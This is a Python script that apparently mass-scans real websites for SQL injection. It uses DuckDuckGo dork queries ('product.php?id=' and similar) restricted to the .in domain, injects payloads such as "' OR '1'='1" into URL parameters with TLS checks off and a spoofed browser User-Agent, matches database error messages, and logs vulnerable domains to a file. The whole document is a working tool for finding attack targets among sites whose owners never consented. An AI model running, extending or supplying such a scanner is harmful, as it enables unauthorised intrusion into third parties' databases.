import requests
from concurrent.futures import ThreadPoolExecutor, as_completed
import urllib3
import re
from urllib.parse import urlparse
import os
import time
import random
import warnings

warnings.filterwarnings("ignore", category=urllib3.exceptions.InsecureRequestWarning)
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

try:
    from ddgs import DDGS
    DDG_AVAILABLE = True
except ImportError:
    try:
        from duckduckgo_search import DDGS
        DDG_AVAILABLE = True
    except ImportError:
        DDG_AVAILABLE = False

RED = "\033[91m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
CYAN = "\033[96m"
RESET = "\033[0m"

sql_paylods = [
    "'", 
    "' OR '1'='1", 
    "' OR '1'='1' -- ",
    "\" OR \"1\"=\"1",
    ") OR ('1'='1"
]

sql_err_dict = {
    "You have an error in your SQL syntax": "MySQL Error-based",
    "Warning: mysql_fetch": "MySQL Fetch Warning",
    "unclosed quotation mark after the character string": "MS SQL Server Error",
    "Microsoft OLE DB Provider for SQL Server": "OLE DB SQL Server",
    "ODBC SQL Server Driver": "ODBC SQL Error",
    "Unclosed quotation mark": "General Unclosed Quote",
    "PostgreSQL query failed": "PostgreSQL Error"
}

def test_single_pylod(session, base_url, param_val, payload):
    test_url = base_url + param_val + payload
    try:
        r = session.get(test_url, timeout=4, verify=False, headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"})
        content = r.text
        for err_sig, err_type in sql_err_dict.items():
            if err_sig.lower() in content.lower():
                return {
                    "url": test_url,
                    "payload": payload,
                    "type": err_type,
                    "signature": err_sig
                }
    except requests.RequestException:
        pass
    return None

def get_domian(url):
    parsed = urlparse(url)
    return parsed.netloc.lower()

def check_sql_inj(url):
    match = re.search(r'([?&])([^=]+)=([^&]+)', url)
    if not match:
        return None

    separator, param_name, param_val = match.groups()
    base_url = url.split(f"{param_name}=")[0] + f"{param_name}="

    with requests.Session() as session:
        with ThreadPoolExecutor(max_workers=len(sql_paylods)) as executor:
            futures = [executor.submit(test_single_pylod, session, base_url, param_val, p) for p in sql_paylods]
            for future in as_completed(futures):
                res = future.result()
                if res:
                    return res
    return None

def load_old_doms():
    old_doms = set()
    if os.path.exists("vulnerable.txt"):
        with open("vulnerable.txt", "r", encoding="utf-8") as f:
            for line in f:
                parts = line.split(" | ")
                if parts:
                    dom = get_domian(parts[0].strip())
                    if dom:
                        old_doms.add(dom)
    return old_doms

def main():
    seen_doms = load_old_doms()
    if seen_doms:
        print(f"{GREEN}[+] Loaded {len(seen_doms)} previously found domains.{RESET}")

    dorks_list = [
        'product.php?id=', 'item.php?id=', 'detail.php?id=', 
        'view_detail.php?id=', 'article.php?id=', 'news_view.php?id=',
        'store.php?cat=', 'shop.php?id=', 'profile.php?id='
    ]
    
    busns_words = ['store', 'shop', 'market', 'news', 'portal', 'site', 'company']
    target_tld = ".in"
    target_vulns = 5
    vuln_counter = 0
    
    if not DDG_AVAILABLE:
        print(f"{RED}[!] Please install ddgs: pip install ddgs{RESET}")
        return

    print(f"{CYAN}[+] Scanning  for {target_tld} structured targets...{RESET}")

    while vuln_counter < target_vulns:
        urls = []
        dork = random.choice(dorks_list)
        keyword = random.choice(busns_words)
        query = f"site:{target_tld} {keyword} {dork}"
        
        try:
            with DDGS() as ddgs:
                print(f"{YELLOW}[*] Query: {query}{RESET}")
                results = ddgs.text(query, max_results=20, timeout=5)
                if results:
                    for r in results:
                        url = r.get('href')
                        if url and '=' in url and target_tld in url:
                            domain = get_domian(url)
                            if domain and domain not in seen_doms:
                                urls.append(url)
        except Exception:
            time.sleep(1)
            continue

        if not urls:
            time.sleep(1)
            continue

        random.shuffle(urls)

        with ThreadPoolExecutor(max_workers=15) as executor:
            future_to_url = {executor.submit(check_sql_inj, url): url for url in urls}
            
            for future in as_completed(future_to_url):
                if vuln_counter >= target_vulns:
                    break
                    
                try:
                    result = future.result()
                    if result:
                        hit_domain = get_domian(result['url'])
                        if hit_domain in seen_doms:
                            continue
                        
                        seen_doms.add(hit_domain)
                        vuln_counter += 1
                        
                        print(f"\n{RED}[!] TARGET FOUND IN {target_tld} #{vuln_counter}!{RESET}")
                        print(f"{YELLOW}URL:{RESET} {result['url']}")
                        print(f"{YELLOW}Domain:{RESET} {hit_domain}")
                        print(f"{YELLOW}Type:{RESET} {result['type']}")
                        
                        with open("vulnerable.txt", "a", encoding="utf-8") as f:
                            f.write(f"{result['url']} | Payload: {result['payload']} | Type: {result['type']}\n")
                            
                        if vuln_counter >= target_vulns:
                            break
                except Exception:
                    continue
        
        time.sleep(random.uniform(1.0, 2.0))

    print(f"\n{GREEN}[+] Le Target reached! Results saved to vulnerable.txt{RESET}")

if __name__ == "__main__":
    main()